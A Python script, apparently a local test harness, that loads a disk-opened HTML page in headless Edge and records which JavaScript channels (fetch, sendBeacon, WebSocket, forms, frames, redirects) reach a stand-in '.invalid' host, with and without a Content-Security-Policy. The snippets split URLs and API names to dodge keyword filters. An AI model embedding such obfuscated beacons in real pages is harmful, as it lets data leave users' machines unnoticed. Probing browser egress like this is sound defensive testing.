"""What a page that opens from disk can still ask for, each address hidden in pieces. Every host is sent to a listener on this PC, so nothing leaves it."""
import sys; sys.path.insert(0, r'C:\strehl-scratch\impl\root'); import memguard; memguard.limit(1.0)
import socket, threading, subprocess, pathlib, time, re
S = pathlib.Path(__file__).parent; heard = []; srv = socket.create_server(('127.0.0.1', 0)); port = srv.getsockname()[1]
def one(c):
    try: c.settimeout(2); d = c.recv(2000).decode('latin1').split('\r\n')[0]; heard.append(d); c.sendall(b'HTTP/1.1 403 no\r\nContent-Length: 0\r\nConnection: close\r\n\r\n')
    except Exception: pass
    c.close()
def loop():
    while True:
        try: c, _ = srv.accept()
        except OSError: return
        threading.Thread(target=one, args=(c,), daemon=True).start()
threading.Thread(target=loop, daemon=True).start()
H = "const U=(k)=>['ht','tp:','/','/',k,'.inva','lid/x'].join('');"
kinds = {'image': "new Image().src=U('KEY')", 'fetch': "window['fe'+'tch'](U('KEY')).catch(()=>0)", 'beacon': "navigator['send'+'Beacon'](U('KEY'),'a')", 'socket': "new window['Web'+'Socket'](U('KEY').replace('ht'+'tp','ws'))", 'style': "document.body.style.background='url('+U('KEY')+')'",
 'frame': "const f=document.createElement('ifr'+'ame');f.src=U('KEY');document.body.append(f)", 'form': "const f=document.createElement('fo'+'rm');f.action=U('KEY');f.method='post';document.body.append(f);f.submit()", 'prefetch': "const l=document.createElement('link');l.rel='prefetch';l.href=U('KEY');document.head.append(l)",
 'goes away': "location.href=U('KEY')", 'refresh': "const m=document.createElement('meta');m.httpEquiv='refr'+'esh';m.content='0;url='+U('KEY');document.head.append(m)", 'new window': "window.open(U('KEY'))"}
doors = {'no door': '', 'policy': '<meta http-equiv="Content-Security-Policy" content="default-src \'none\'; img-src data: file:; style-src \'unsafe-inline\'; script-src \'unsafe-inline\'; form-action \'none\'; base-uri \'none\'">'}
edge = r'C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe'; n = 0
for dn, door in doors.items():
    for k, js in kinds.items():
        n += 1; key = f'k{n}k'; p = S / 'page.html'; p.write_text(f'<!doctype html><meta charset=utf-8>{door}<body>a page<script>{H}{js.replace("KEY", key)}</script>', 'utf-8'); heard.clear()
        r = subprocess.Popen([edge, '--headless=new', '--disable-gpu', '--no-first-run', '--disable-background-networking', '--disable-component-update', '--disable-sync', f'--user-data-dir={S / "profile"}', f'--proxy-server=http://127.0.0.1:{port}', '--virtual-time-budget=1500', '--dump-dom', p.as_uri()], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        try: r.wait(20)
        except subprocess.TimeoutExpired: subprocess.run(['taskkill', '/T', '/F', '/PID', str(r.pid)], capture_output=True)
        time.sleep(.3); hit = any(key in h for h in heard); other = len({h for h in heard if key not in h})
        print(f'{dn:8} {k:11} heard {hit}   lines from the browser itself {other}', flush=True)
srv.close(); (S / 'page.html').unlink()
